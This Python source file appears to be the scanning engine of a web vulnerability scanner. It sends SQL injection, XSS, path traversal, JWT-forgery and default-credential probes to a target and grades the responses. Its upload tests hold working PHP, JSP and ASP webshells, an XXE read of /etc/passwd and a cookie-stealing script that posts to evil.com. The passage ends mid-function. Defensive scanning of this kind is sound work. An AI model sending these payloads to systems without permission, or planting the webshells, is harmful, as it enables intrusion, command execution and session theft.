"""
Core scanning engine for vulnerability detection
Production-grade: real HTTP injection, real response analysis, no false-positive shortcuts
"""

import asyncio
import ssl
import socket
import time
import uuid
import datetime
from typing import Any, Callable, Dict, List, Optional, Tuple
from urllib.parse import urljoin, urlparse

import sys
import os
sys.path.append(os.path.join(os.path.dirname(__file__), '..', '..'))

from shared.models import ScanConfig, ScanMode, TestResult, TestStatus, VulnerabilityLevel, TestCategory
from shared.utils import get_logger, SecurityHTTPClient, get_response_error, query_osv_api, enrich_results
from .payloads import PayloadDatabase
from .tool_integrations import RealToolSuite, extract_packages_from_manifest
from . import vapt_modules

logger = get_logger(__name__)



class ScannerEngine:
    """Production vulnerability scanning engine (V2: Real Tools/APIs + Built-in Probes)"""

    def __init__(self):
        self.payload_db = PayloadDatabase()
        self.real_tools = RealToolSuite()

    async def execute_scan(
        self,
        config: ScanConfig,
        scan_id: str,
        progress_callback: Optional[Callable[[Dict[str, Any]], None]] = None,
    ) -> List[TestResult]:
        logger.info(f"Starting scan {scan_id} for {config.target_url} (mode={config.scan_mode.value})")

        state = {
            "completed": 0,
            "total": max(1, len(config.test_categories) + (1 if config.scan_mode != ScanMode.PAYLOADS_ONLY else 0)),
            "tests_run": 0,
            "vulns_found": 0,
        }

        def _emit(task_label: str, batch: Optional[List[TestResult]] = None, done_step: bool = False):
            if batch is not None:
                state["tests_run"] += len(batch)
                state["vulns_found"] += sum(1 for r in batch if r.is_security_issue())
                if done_step:
                    state["completed"] += 1
            if progress_callback:
                pct = min(95.0, (state["completed"] / state["total"]) * 95.0)
                msg = None
                if batch is not None:
                    issues = sum(1 for r in batch if r.is_security_issue())
                    msg = f"[scanner] {task_label}: {len(batch)} check(s), {issues} issue(s)"
                else:
                    msg = f"[scanner] Running {task_label}..."
                progress_callback({
                    "current_task": task_label,
                    "progress": round(pct, 1),
                    "tests_run": state["tests_run"],
                    "vulns_found": state["vulns_found"],
                    "event": msg,
                })

        def _on_tool_event(label: str, batch: Optional[List[TestResult]]):
            _emit(label, batch=batch, done_step=False)

        async def _run_category(category: TestCategory):
            if not config.is_category_enabled(category):
                return []
            cat_name = category.value
            _emit(cat_name, batch=None)
            try:
                out = await self._test_category(category, config, scan_id)
            except Exception as e:
                logger.error(f"Category {category} failed: {e}")
                out = []
            _emit(cat_name, batch=out, done_step=True)
            return out

        if config.scan_mode == ScanMode.TOOLS_ONLY:
            _emit("real tools & threat-intel APIs")
            results = enrich_results(await self.real_tools.run_for_config(config, scan_id, on_event=_on_tool_event))
            state["completed"] = state["total"]
            logger.info(f"Scan {scan_id} (tools_only) completed — {len(results)} results")
            return results

        if config.scan_mode == ScanMode.HYBRID:
            async def _run_tools_step():
                out = await self.real_tools.run_for_config(config, scan_id, on_event=_on_tool_event)
                state["completed"] += 1
                return out

            tool_task = _run_tools_step()
            builtin_tasks = [_run_category(c) for c in config.test_categories]
            gathered = await asyncio.gather(tool_task, *builtin_tasks)
            tool_results = gathered[0] or []
            category_results = gathered[1:]
            results = enrich_results(list(tool_results) + [r for batch in category_results for r in batch])
            logger.info(
                f"Scan {scan_id} (hybrid) completed — {len(tool_results)} real-tool + "
                f"{len(results) - len(tool_results)} built-in results"
            )
            return results

        category_results = await asyncio.gather(
            *[_run_category(c) for c in config.test_categories]
        )
        results = enrich_results([r for batch in category_results for r in batch])
        logger.info(f"Scan {scan_id} (payloads_only) completed — {len(results)} results")
        return results

    async def _test_category(self, category: TestCategory, config: ScanConfig, scan_id: str) -> List[TestResult]:
        category_map = {
            TestCategory.SQL_INJECTION: self._test_sql_injection,
            TestCategory.PATH_TRAVERSAL: self._test_path_traversal,
            TestCategory.XSS: self._test_xss,
            TestCategory.AUTHENTICATION_BYPASS: self._test_auth_bypass,
            TestCategory.RATE_LIMITING: self._test_rate_limiting,
            TestCategory.BOT_DETECTION: self._test_bot_detection,
            TestCategory.API_ENUMERATION: self._test_api_enumeration,
            TestCategory.FILE_UPLOAD_SECURITY: self._test_file_upload,
            TestCategory.INFORMATION_DISCLOSURE: self._test_info_disclosure,
            TestCategory.CSRF_PROTECTION: self._test_csrf_protection,
            TestCategory.SECURITY_HEADERS: self._test_security_headers,
            TestCategory.SSL_TLS_SECURITY: self._test_ssl_tls,
            TestCategory.COMMAND_INJECTION: self._test_command_injection,
            TestCategory.XXE_INJECTION: self._test_xxe_injection,
            TestCategory.CORS_MISCONFIGURATION: self._test_cors,
            TestCategory.SSRF: self._test_ssrf,
            TestCategory.IDOR: self._test_idor,
            TestCategory.BROKEN_ACCESS_CONTROL: self._test_broken_access_control,
            TestCategory.API_SECURITY: self._test_api_security,
            TestCategory.AUTH_FLOW_TESTING: self._test_auth_flows,
            TestCategory.SUPPLY_CHAIN: self._test_supply_chain,
            TestCategory.ERROR_HANDLING: self._test_error_handling,
            TestCategory.SSTI: vapt_modules.scan_ssti,
            TestCategory.NOSQL_INJECTION: vapt_modules.scan_nosql_injection,
            TestCategory.CRLF_INJECTION: vapt_modules.scan_crlf_injection,
            TestCategory.CACHE_POISONING: vapt_modules.scan_cache_poisoning,
            TestCategory.DESERIALIZATION: vapt_modules.scan_deserialization,
            TestCategory.JS_SECRETS: vapt_modules.scan_js_secrets,
            TestCategory.SUBDOMAIN_TAKEOVER: vapt_modules.scan_subdomain_takeover,
            TestCategory.CLOUD_STORAGE: vapt_modules.scan_cloud_storage,
            TestCategory.WEBSOCKET_SECURITY: vapt_modules.scan_websocket_security,
            TestCategory.HTTP_SMUGGLING: vapt_modules.scan_http_smuggling,
        }
        fn = category_map.get(category)
        if fn:
            return await fn(config, scan_id)
        logger.warning(f"Unknown category: {category}")
        return []

    #--- SQL Injection ---

    async def _test_sql_injection(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        payloads = self.payload_db.get_sql_injection_payloads()
        endpoints = self.payload_db.get_injectable_endpoints()
        ic = config.get_intensity_config()
        if ic["max_payloads"]:
            payloads = payloads[: ic["max_payloads"]]
        if ic["max_endpoints"]:
            endpoints = endpoints[: ic["max_endpoints"]]

        async with SecurityHTTPClient(config) as client:
            async def _probe(endpoint, field, method, payload):
                inject_as = "query" if method == "GET" else "form"
                test_id = f"{scan_id}-sqli-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        method, endpoint, payload,
                        inject_as=inject_as, field_name=field,
                    )
                    elapsed = time.time() - t0
                    status, level, details = self._analyze_sql_response(resp, payload, elapsed)
                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)
                return TestResult(
                    id=test_id,
                    category="SQL Injection",
                    test_name=f"SQLi {method} {endpoint} [{field}]",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=payload,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=_sqli_recommendation(level),
                )

            tasks = [
                _probe(endpoint, field, method, payload)
                for endpoint, field, methods in endpoints
                for payload in payloads
                for method in methods
            ]
            return list(await asyncio.gather(*tasks))

    def _analyze_sql_response(self, resp, payload: str, elapsed: float) -> Tuple:
        err = get_response_error(resp)
        if err:
            return TestStatus.ERROR, None, err
        body = getattr(resp, "text_content", "").lower()
        code = getattr(resp, "status", 0)

        if code == 403 or any(w in body for w in [
            "access denied", "blocked", "waf", "firewall", "forbidden",
            "security violation", "illegal request",
        ]):
            return TestStatus.BLOCKED, None, "Request blocked by WAF/security layer"

        db_errors = [
            # MySQL
            "you have an error in your sql syntax", "warning: mysql_",
            "mysql_fetch_array()", "mysql_num_rows()",
            "supplied argument is not a valid mysql",
            # PostgreSQL
            "pg_query():", "pg_exec():",
            "unterminated quoted string at or near",
            "syntax error at or near",
            # MSSQL
            "microsoft ole db provider for sql server",
            "odbc sql server driver",
            "unclosed quotation mark after the character string",
            "incorrect syntax near",
            # Oracle
            "ora-01756:", "ora-00933:", "ora-00907:",
            "quoted string not properly terminated",
            # SQLite
            "sqlite_query()", "sqlite3.operationalerror", "unrecognized token",
            # Generic
            "sql syntax", "division by zero", "column not found",
            "table doesn't exist", "unknown column",
        ]
        if any(e in body for e in db_errors):
            return (
                TestStatus.VULNERABLE,
                VulnerabilityLevel.HIGH,
                f"Database error exposed — error-based SQLi confirmed with payload: {payload[:50]}",
            )

        sleep_payloads = ["sleep(", "waitfor delay", "pg_sleep(", "benchmark("]
        if any(s in payload.lower() for s in sleep_payloads) and elapsed >= 4.5:
            return (
                TestStatus.VULNERABLE,
                VulnerabilityLevel.HIGH,
                f"Time-based blind SQLi confirmed — response delayed {elapsed:.1f}s",
            )

        if "union" in payload.lower() and code == 200:
            union_indicators = ["information_schema", "table_name", "column_name", "version()"]
            if any(i in body for i in union_indicators):
                return (
                    TestStatus.VULNERABLE,
                    VulnerabilityLevel.CRITICAL,
                    f"Union-based SQLi confirmed — schema data extracted with payload: {payload[:50]}",
                )

        if code == 500:
            return (
                TestStatus.VULNERABLE,
                VulnerabilityLevel.MEDIUM,
                f"Internal server error triggered — possible SQLi with payload: {payload[:50]}",
            )

        return TestStatus.PASSED, None, "No SQL injection indicator detected"

    #--- Path Traversal ---

    async def _test_path_traversal(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        payloads = self.payload_db.get_path_traversal_payloads()
        ic = config.get_intensity_config()
        if ic["max_payloads"]:
            payloads = payloads[: ic["max_payloads"]]

        targets = [
            ("/api/files/", "path", "query"),
            ("/api/files/", "filename", "query"),
            ("/api/download/", "file", "query"),
            ("/api/download/", "path", "query"),
            ("/api/static/", "name", "query"),
            ("/api/read/", "file", "query"),
            ("/download", "file", "query"),
            ("/files", "path", "query"),
        ]

        async with SecurityHTTPClient(config) as client:
            async def _probe(endpoint, field, inject_as, payload):
                test_id = f"{scan_id}-path-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        "GET", endpoint, payload,
                        inject_as=inject_as, field_name=field,
                    )
                    elapsed = time.time() - t0
                    status, level, details = self._analyze_path_traversal_response(resp, payload)
                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)
                return TestResult(
                    id=test_id,
                    category="Path Traversal",
                    test_name=f"Path Traversal {endpoint} [{field}]",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method="GET",
                    payload=payload,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations="Validate and sanitize file paths; use allowlists; chroot/jail file access",
                )

            tasks = [
                _probe(endpoint, field, inject_as, payload)
                for endpoint, field, inject_as in targets
                for payload in payloads
            ]
            return list(await asyncio.gather(*tasks))

    def _analyze_path_traversal_response(self, resp, payload: str) -> Tuple:
        err = get_response_error(resp)
        if err:
            return TestStatus.ERROR, None, err
        body = getattr(resp, "text_content", "")
        body_lower = body.lower()
        code = getattr(resp, "status", 0)

        if code == 403 or "access denied" in body_lower or "forbidden" in body_lower:
            return TestStatus.BLOCKED, None, "Path traversal attempt blocked"

        unix_indicators = [
            "root:x:0:0:", "daemon:x:", "bin:x:", "nobody:x:",
            "root:!:", "root:*:",
            "linux version", "bogomips",
            "path=", "home=", "shell=",
        ]
        windows_indicators = [
            "[boot loader]", "[operating systems]",
            "[fonts]", "[extensions]",
            "windows registry editor",
        ]
        if any(i in body_lower for i in unix_indicators + windows_indicators):
            return (
                TestStatus.VULNERABLE,
                VulnerabilityLevel.CRITICAL,
                f"Path traversal confirmed — sensitive file content returned with payload: {payload[:60]}",
            )

        if code == 200 and len(body) > 500:
            file_content_hints = ["#!/", "<?php", "<?xml", "<!doctype", "[section]", "# generated"]
            if any(h in body_lower for h in file_content_hints):
                return (
                    TestStatus.VULNERABLE,
                    VulnerabilityLevel.HIGH,
                    f"Possible path traversal — file-like content returned with payload: {payload[:60]}",
                )

        return TestStatus.PASSED, None, "No path traversal vulnerability detected"

    #--- XSS ---

    async def _test_xss(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        payloads = self.payload_db.get_xss_payloads()
        ic = config.get_intensity_config()
        if ic["max_payloads"]:
            payloads = payloads[: ic["max_payloads"]]

        targets = [
            ("/api/search/", "q", "GET", "query"),
            ("/api/search/", "query", "GET", "query"),
            ("/search", "q", "GET", "query"),
            ("/api/comments/", "content", "POST", "form"),
            ("/api/feedback/", "message", "POST", "form"),
            ("/api/users/profile/", "name", "POST", "json"),
            ("/api/messages/", "body", "POST", "json"),
        ]

        async with SecurityHTTPClient(config) as client:
            async def _probe(endpoint, field, method, inject_as, payload):
                test_id = f"{scan_id}-xss-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        method, endpoint, payload,
                        inject_as=inject_as, field_name=field,
                    )
                    elapsed = time.time() - t0
                    status, level, details = self._analyze_xss_response(resp, payload)
                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)
                return TestResult(
                    id=test_id,
                    category="XSS",
                    test_name=f"XSS {method} {endpoint} [{field}]",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=payload,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations="Encode all user output; enforce strict CSP; use HTTPOnly cookies",
                )

            tasks = [
                _probe(endpoint, field, method, inject_as, payload)
                for endpoint, field, method, inject_as in targets
                for payload in payloads
            ]
            return list(await asyncio.gather(*tasks))

    def _analyze_xss_response(self, resp, payload: str) -> Tuple:
        err = get_response_error(resp)
        if err:
            return TestStatus.ERROR, None, err
        body = getattr(resp, "text_content", "")
        body_lower = body.lower()
        code = getattr(resp, "status", 0)

        if code == 403 or "blocked" in body_lower or "waf" in body_lower:
            return TestStatus.BLOCKED, None, "XSS attempt blocked"

        if payload in body:
            return (
                TestStatus.VULNERABLE,
                VulnerabilityLevel.HIGH,
                f"Reflected XSS confirmed — payload returned unencoded: {payload[:60]}",
            )

        dangerous_fragments = [
            "<script", "javascript:", "onerror=", "onload=", "onfocus=",
            "onmouseover=", "<svg", "<iframe", "<img src=x",
        ]
        reflected = [f for f in dangerous_fragments if f in body_lower and f in payload.lower()]
        if reflected:
            return (
                TestStatus.VULNERABLE,
                VulnerabilityLevel.MEDIUM,
                f"Partial XSS reflection — dangerous fragments not encoded: {reflected}",
            )

        return TestStatus.PASSED, None, "No XSS reflection detected"

    #--- Authentication Bypass ---

    async def _test_auth_bypass(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        results = []

        # JWT none-algorithm token: header.payload with alg=none, no signature
        jwt_none = (
            "eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0"   # {"typ":"JWT","alg":"none"}
            ".eyJ1c2VyX2lkIjoxLCJyb2xlIjoiYWRtaW4iLCJleHAiOjk5OTk5OTk5OTl9"  # {"user_id":1,"role":"admin","exp":9999999999}
            "."
        )
        # JWT with HS256 but invalid signature
        jwt_invalid_sig = (
            "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9"
            ".eyJ1c2VyX2lkIjoxLCJyb2xlIjoiYWRtaW4iLCJleHAiOjk5OTk5OTk5OTl9"
            ".INVALIDSIGNATUREXXXXXXXXXXXXXXXXXXXXXXX"
        )

        bypass_cases = [
            # (description, endpoint, method, extra_headers, json_body, expected_protected_codes)
            ("JWT None Algorithm", "/api/users/profile/", "GET",
             {"Authorization": f"Bearer {jwt_none}"}, None, (401, 403)),
            ("JWT Invalid Signature", "/api/users/profile/", "GET",
             {"Authorization": f"Bearer {jwt_invalid_sig}"}, None, (401, 403)),
            ("JWT Empty Bearer", "/api/users/profile/", "GET",
             {"Authorization": "Bearer "}, None, (401, 403)),
            ("No Auth Header", "/api/users/profile/", "GET",
             {}, None, (401, 403)),
            ("X-Forwarded-For Localhost Bypass", "/api/admin/", "GET",
             {"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1"}, None, (401, 403, 404)),
            ("X-Original-URL Admin Bypass", "/", "GET",
             {"X-Original-URL": "/admin/", "X-Rewrite-URL": "/admin/"}, None, (401, 403, 404)),
            ("Default Creds admin/admin", "/api/auth/login/", "POST",
             {}, {"username": "admin", "password": "admin"}, (401, 403, 400)),
            ("Default Creds admin/password", "/api/auth/login/", "POST",
             {}, {"username": "admin", "password": "password"}, (401, 403, 400)),
            ("Default Creds admin/123456", "/api/auth/login/", "POST",
             {}, {"username": "admin", "password": "123456"}, (401, 403, 400)),
            ("SQLi in Username", "/api/auth/login/", "POST",
             {}, {"username": "' OR '1'='1' --", "password": "x"}, (401, 403, 400)),
            ("SQLi UNION Login", "/api/auth/login/", "POST",
             {}, {"username": "admin' UNION SELECT 1,1,1 --", "password": "x"}, (401, 403, 400)),
            ("Mass Assignment Role Escalation", "/api/users/profile/", "POST",
             {}, {"role": "admin", "is_admin": True, "permissions": ["*"]}, (400, 403, 422)),
        ]

        async with SecurityHTTPClient(config) as client:
            for description, endpoint, method, extra_headers, json_body, protected_codes in bypass_cases:
                test_id = f"{scan_id}-auth-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        method, endpoint,
                        headers=extra_headers,
                        json_body=json_body,
                        inject_as="json" if json_body else "query",
                    )
                    elapsed = time.time() - t0
                    err = get_response_error(resp)
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    if err:
                        status, level, details = TestStatus.ERROR, None, err
                    elif code in protected_codes:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Correctly rejected ({code}): {description}"
                    elif code == 200:
                        auth_content = any(k in body for k in [
                            "user_id", "username", "email", "profile", "token",
                            "role", "permissions", "admin",
                        ])
                        if auth_content:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"Authentication bypass confirmed — protected data returned: {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"200 returned but no auth-gated content detected: {description}"
                    elif code in (301, 302):
                        location = getattr(resp, "headers", {}).get("location", "")
                        if "login" in location.lower():
                            status = TestStatus.PASSED
                            level = None
                            details = f"Redirected to login — properly protected: {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Redirect to {location}: {description}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Response {code} — not a bypass: {description}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Authentication Bypass",
                    test_name=description,
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=str(json_body) if json_body else str(extra_headers),
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations="Enforce strict JWT validation; disable alg=none; use strong credential policies; validate all auth headers server-side",
                ))

        return results

    #--- Rate Limiting ---

    async def _test_rate_limiting(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        results = []

        rate_limit_targets = [
            ("/api/auth/login/", "POST", {"username": "probe", "password": "probe"}, 30),
            ("/api/auth/register/", "POST", {"username": "probe", "email": "p@p.com", "password": "probe"}, 20),
            ("/api/password-reset/", "POST", {"email": "probe@probe.com"}, 20),
            ("/api/search/", "GET", None, 50),
            ("/api/", "GET", None, 100),
        ]

        async with SecurityHTTPClient(config) as client:
            for endpoint, method, json_body, burst_count in rate_limit_targets:
                test_id = f"{scan_id}-ratelimit-{uuid.uuid4().hex[:16]}"
                responses_429 = 0
                first_429_at = None
                errors = 0
                t0 = time.time()

                try:
                    tasks = []
                    for i in range(burst_count):
                        body = dict(json_body) if json_body else None
                        if body and "username" in body:
                            body["username"] = f"probe_{i}"
                        tasks.append(
                            client.make_async_request(
                                method, endpoint,
                                json_body=body,
                                inject_as="json" if body else "query",
                            )
                        )

                    responses = await asyncio.gather(*tasks, return_exceptions=True)

                    conn_err = None
                    for idx, resp in enumerate(responses):
                        if isinstance(resp, Exception):
                            errors += 1
                            conn_err = conn_err or str(resp)
                            continue
                        err = get_response_error(resp)
                        if err:
                            errors += 1
                            conn_err = conn_err or err
                            continue
                        code = getattr(resp, "status", 0)
                        body_text = getattr(resp, "text_content", "").lower()
                        if code == 429 or "rate limit" in body_text or "too many requests" in body_text:
                            responses_429 += 1
                            if first_429_at is None:
                                first_429_at = idx + 1

                    elapsed = time.time() - t0

                    if errors >= burst_count:
                        status = TestStatus.ERROR
                        level = None
                        details = f"All {burst_count} rate-limit probes failed on {endpoint}: {conn_err}"
                    elif responses_429 > 0:
                        status = TestStatus.PASSED
                        level = None
                        details = (
                            f"Rate limiting active on {endpoint} — "
                            f"{responses_429}/{burst_count} requests blocked, "
                            f"first 429 at request #{first_429_at}"
                        )
                    else:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.MEDIUM
                        details = (
                            f"No rate limiting detected on {endpoint} — "
                            f"{burst_count} concurrent requests all succeeded "
                            f"({errors} errors) in {elapsed:.1f}s"
                        )

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Rate Limiting",
                    test_name=f"Burst {burst_count}x {method} {endpoint}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    service_name="scanner",
                    details=details,
                    recommendations="Implement per-IP and per-account rate limiting; use exponential backoff; add CAPTCHA on auth endpoints",
                ))

        return results

    #--- Bot Detection ---

    async def _test_bot_detection(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        results = []

        malicious_agents = self.payload_db.get_malicious_user_agents()
        probe_endpoints = [
            "/api/auth/login/",
            "/api/users/",
            "/api/admin/",
            "/",
        ]

        async with SecurityHTTPClient(config) as client:
            for agent in malicious_agents:
                for endpoint in probe_endpoints:
                    test_id = f"{scan_id}-bot-{uuid.uuid4().hex[:16]}"
                    resp = None
                    elapsed = 0.0
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(
                            "GET", endpoint,
                            headers={"User-Agent": agent},
                        )
                        elapsed = time.time() - t0
                        err = get_response_error(resp)
                        code = getattr(resp, "status", 0)
                        body = getattr(resp, "text_content", "").lower()

                        blocked = (
                            code in (403, 406, 429)
                            or "access denied" in body
                            or "request blocked" in body
                            or "you have been blocked" in body
                            or "bot detected" in body
                            or "automated traffic" in body
                            or "captcha" in body
                        )

                        if err:
                            status = TestStatus.ERROR
                            level = None
                            details = f"Request failed for UA '{agent}' on {endpoint}: {err}"
                        elif blocked:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Scanner UA '{agent}' correctly blocked on {endpoint} ({code})"
                        else:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = f"Scanner UA '{agent}' not blocked on {endpoint} — responded {code}"

                    except Exception as e:
                        status, level, details = TestStatus.ERROR, None, str(e)

                    results.append(TestResult(
                        id=test_id,
                        category="Bot Detection",
                        test_name=f"UA: {agent[:40]} → {endpoint}",
                        status=status,
                        vulnerability_level=level,
                        target_url=urljoin(config.target_url, endpoint),
                        method="GET",
                        payload=agent,
                        response_code=getattr(resp, "status", None),
                        response_time=elapsed,
                        service_name="scanner",
                        details=details,
                        recommendations="Implement UA-based bot detection; use CAPTCHA; integrate threat intelligence feeds",
                    ))

        return results

    #--- API Enumeration ---

    async def _test_api_enumeration(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        results = []

        sensitive_targets = self.payload_db.get_sensitive_endpoints()
        http_verbs = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "TRACE"]

        async with SecurityHTTPClient(config) as client:
            for endpoint in sensitive_targets:
                test_id = f"{scan_id}-enum-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request("GET", endpoint)
                    elapsed = time.time() - t0
                    err = get_response_error(resp)
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()
                    headers = getattr(resp, "headers", {})

                    sensitive_patterns = [
                        "password", "passwd", "secret", "api_key", "apikey",
                        "private_key", "access_token", "auth_token", "bearer",
                        "database_url", "db_password", "aws_secret",
                        "private", "confidential", "internal",
                    ]

                    if err:
                        status = TestStatus.ERROR
                        level = None
                        details = f"Probe failed for {endpoint}: {err}"
                    elif code == 200:
                        found = [p for p in sensitive_patterns if p in body]
                        if found:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"Sensitive data exposed at {endpoint}: patterns found: {found}"
                        elif endpoint in ("/robots.txt", "/sitemap.xml", "/security.txt", "/.well-known/security.txt"):
                            status = TestStatus.PASSED
                            level = None
                            details = f"Public discovery endpoint {endpoint} accessible (200) with no sensitive data exposed"
                        else:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.LOW
                            details = f"Endpoint {endpoint} accessible (200) — review content manually"
                    elif code in (401, 403):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Endpoint {endpoint} properly access-controlled ({code})"
                    elif code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Endpoint {endpoint} not found (404)"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Endpoint {endpoint} returned {code}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="API Enumeration",
                    test_name=f"Probe GET {endpoint}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method="GET",
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations="Disable debug/admin endpoints in production; enforce authentication on all API routes",
                ))

            # TRACE method check (enables XST attacks)
            trace_test_id = f"{scan_id}-enum-trace"
            try:
                resp = await client.make_async_request("TRACE", "/")
                err = get_response_error(resp)
                code = getattr(resp, "status", 0)
                body = getattr(resp, "text_content", "").lower()
                if err:
                    status = TestStatus.ERROR
                    level = None
                    details = f"HTTP TRACE check failed: {err}"
                elif code == 200 or "trace" in body:
                    status = TestStatus.VULNERABLE
                    level = VulnerabilityLevel.MEDIUM
                    details = "HTTP TRACE method enabled — Cross-Site Tracing (XST) attack possible"
                else:
                    status = TestStatus.PASSED
                    level = None
                    details = f"HTTP TRACE method disabled ({code})"
            except Exception as e:
                status, level, details = TestStatus.ERROR, None, str(e)

            results.append(TestResult(
                id=trace_test_id,
                category="API Enumeration",
                test_name="HTTP TRACE Method",
                status=status,
                vulnerability_level=level,
                target_url=config.target_url,
                method="TRACE",
                service_name="scanner",
                details=details,
                recommendations="Disable HTTP TRACE method on all web servers",
            ))

        return results
    #--- File Upload Security ---

    async def _test_file_upload(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        results = []

        upload_cases = [
            # (description, filename, content_type, content_bytes, severity_if_accepted)
            ("PHP Webshell", "shell.php",
             "application/x-php", b"<?php system($_GET['cmd']); ?>",
             VulnerabilityLevel.CRITICAL),
            ("PHP5 Webshell", "shell.php5",
             "application/x-php", b"<?php passthru($_POST['c']); ?>",
             VulnerabilityLevel.CRITICAL),
            ("PHP Disguised as JPEG", "image.php.jpg",
             "image/jpeg", b"<?php echo shell_exec($_GET['e'].' 2>&1'); ?>",
             VulnerabilityLevel.CRITICAL),
            ("JSP Webshell", "shell.jsp",
             "application/octet-stream",
             b"<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>",
             VulnerabilityLevel.CRITICAL),
            ("ASP Webshell", "shell.asp",
             "application/octet-stream",
             b"<% Response.Write(CreateObject(\"WScript.Shell\").Exec(Request(\"c\")).StdOut.ReadAll()) %>",
             VulnerabilityLevel.CRITICAL),
            ("SVG with XSS", "xss.svg",
             "image/svg+xml",
             b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(document.cookie)</script></svg>",
             VulnerabilityLevel.HIGH),
            ("HTML File Upload", "page.html",
             "text/html",
             b"<html><script>fetch('https://evil.com?c='+document.cookie)</script></html>",
             VulnerabilityLevel.HIGH),
            ("Double Extension .jpg.php", "file.jpg.php",
             "image/jpeg", b"<?php phpinfo(); ?>",
             VulnerabilityLevel.CRITICAL),
            ("Null Byte Injection", "file.php\x00.jpg",
             "image/jpeg", b"<?php system('id'); ?>",
             VulnerabilityLevel.CRITICAL),
            ("JPEG with PHP payload", "legit.jpg",
             "image/jpeg",
             b"\xff\xd8\xff\xe0" + b"<?php system($_GET['cmd']); ?>",
             VulnerabilityLevel.HIGH),
            ("XML External Entity file", "xxe.xml",
             "application/xml",
             b"<?xml version='1.0'?><!DOCTYPE x [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><x>&xxe;</x>",
             VulnerabilityLevel.HIGH),
            ("ZIP Bomb (simulated)", "bomb.zip",
             "application/zip",
             b"PK\x03\x04" + b"\x00" * 100,  # minimal ZIP header
             VulnerabilityLevel.MEDIUM),
        ]

        upload_endpoints = [
            ("/api/upload/", "file"),
            ("/api/files/upload/", "file"),
            ("/upload/", "upload"),
            ("/api/media/", "media"),
            ("/api/attachments/", "attachment"),
        ]

        async with SecurityHTTPClient(config) as client:
            for endpoint, file_field in upload_endpoints:
                for description, filename, content_type, content, severity in upload_cases:
                    test_id = f"{scan_id}-upload-{uuid.uuid4().hex[:16]}"
                    resp = None
                    elapsed = 0.0
                    t0 = time.time()
                    try:
                        resp = await client.post_multipart(
                            endpoint,
                            fields={},
                            file_field=file_field,
                            filename=filename,
                            file_content=content,
                            content_type=content_type,
                        )
                        elapsed = time.time() - t0
                        code = getattr(resp, "status", 0)
                        body = getattr(resp, "text_content", "").lower()

                        if code in (400, 403, 415, 422, 413):
                            status = TestStatus.PASSED
                            level = None
